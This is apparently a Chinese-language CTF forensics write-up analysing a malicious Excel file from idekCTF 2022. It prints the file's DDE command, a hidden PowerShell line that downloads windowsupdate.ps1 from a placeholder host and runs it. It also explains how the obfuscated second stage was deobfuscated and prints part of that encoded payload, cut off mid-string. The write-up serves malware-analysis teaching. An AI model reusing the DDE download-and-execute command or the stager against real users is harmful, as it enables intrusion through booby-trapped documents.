解压后可以观察到其存在一些xlsx,在检查了不存在模板注入,CVE的情况下可以参考是否存在DDE. 在xl\externalLinks\externalLink1.xml存在 具体可以知道这里执行了命令cmd /c powershell.exe -w hidden $e=(New-Object System.Net.WebClient).DownloadString(\&quot;http://{target_ip}/windowsupdate.ps1\&quot;);IEX $e相关的命令是powershell隐藏运行从http://{target_ip}/windowsupdate.ps1获取内容并且执行 当然你也可以通过选择一些在线沙盒的方式来运行进而拿到参数 类似于any.run:https://app.any.run/tasks/227c2a3f-8be3-443a-9a55-b4f5e8406e17

Documented artifact:

### exploitation: Powershell:

通过上文中我们找到的线索http://{target_ip}/windowsupdate.ps1,但是这是个私有ip没法访问,然后将其放在autopsy进行搜索后,发现后续的阶段存在一些日志的信息中 其日志文件都位于:C:/Windows/System32/winevt/logs/下提取Microsoft-Windows-Sysmon%4Operational.evtx日志并且使用Event Log Explorer加载 可以拿到后续的payload-->windowsupdate.ps1 该payload可以观察,根据powershell恶意样本的分析经验,我们可以得到& ( $sHEllid[1]+$sheLLiD[13]+'X')代表iex 所以我们只需要将其变成echo后再跑即可得到下一阶段 而这里的. ( $PsHoME[21]+$psHOme[34]+'x')即为IEX,将其换成Out-String再次运行 然后可以拿到解密,并将其格式化后

Documented artifact:
& ( $sHEllid[1]+$sheLLiD[13]+'X')( NEW-obJEct Io.cOMPReSSiON.DEFlAteStrEAM( [SyStem.iO.mEMOrySTream] [SysteM.cOnVerT]::FRomBase64STRINg( 'XVldb9vIFf0rflggCVYJREqy44c+jCKWUbtDZRJr2+FiH7asy8iynEWSLSVhf3x5zzkzMgoYkEWRM3fuxznnXr5s7ofXm+Xfqnd3V949ufre3z99f+O23zeH3+52m+bNh2/vvt6vqqfva/fT1YurF5Orly9urue35b+Lori+mc/+M52Xs3kx+1dxPV1Mf1vM5gvfL9+691sXend01TfXhmVw1Vu3DW7u3gf3s1su3Kpy3bD8p/trdD8Ny5/dqnNb506u7tyH4G7d+8H54M523Q9ucPXabYIr3cq7Jtj36DZu+ehWW7t+dHXlfD+uv3L2/ezq4LxbPrhVdG1vz4Xxfrtv/O7G++rt+LtdX7vGLQ/2+/j82daPg90XXIP1KvsczI7xs7Dnm35cd3y+DeP3cb/Rvrk9N35fuNpr/62L/fKz2Y3nbJ1gz8Vx/eXO9uV5uvE+s6cyu2ZY39lz0a6Pv/d23pNb7c3+ws4b8dze9oW9zbDca73Crre27/jZONk72PW1rV+afR6/R9oz2h8H7j+uO4V/wmgf7Lf7g607h/+1Xgs7vPlhr3X2PL+dy2ndvfn/oHhh3Q1+9xZX2L/BuTrFxz75fAyM02j/2faNWC/YOeAP2Luy+Mt/uO5Gu8wOrDtgHcQzWlxL81srOxr4obLfB8TL8f7Gzml+C2NeMU7JjwPzwNbv6Xf4y/LP/Kn80/mRr2Yv4hHsPGfzP/0czE972GP5O57Pp3MhD2Dfib+P667g96niiPMyr73ywdvzyI828FxjPhzoD57bD/QL/dGpTirlw9rWHZBXw7iP5T/qa2txmaJ+cC48v0AdWJ7bd/PnqlI+4ZyIy+iHzzgv9ulsfZyfdq8t/jPFcSq/TFWnqPPR/wfl40zfH5lv9ntFe5nHj1gH9lg

## Source

- Repository: `r3kapig/writeup`
- Path: `20230119-idek2022-Forensics/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230119-idek2022-Forensics/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
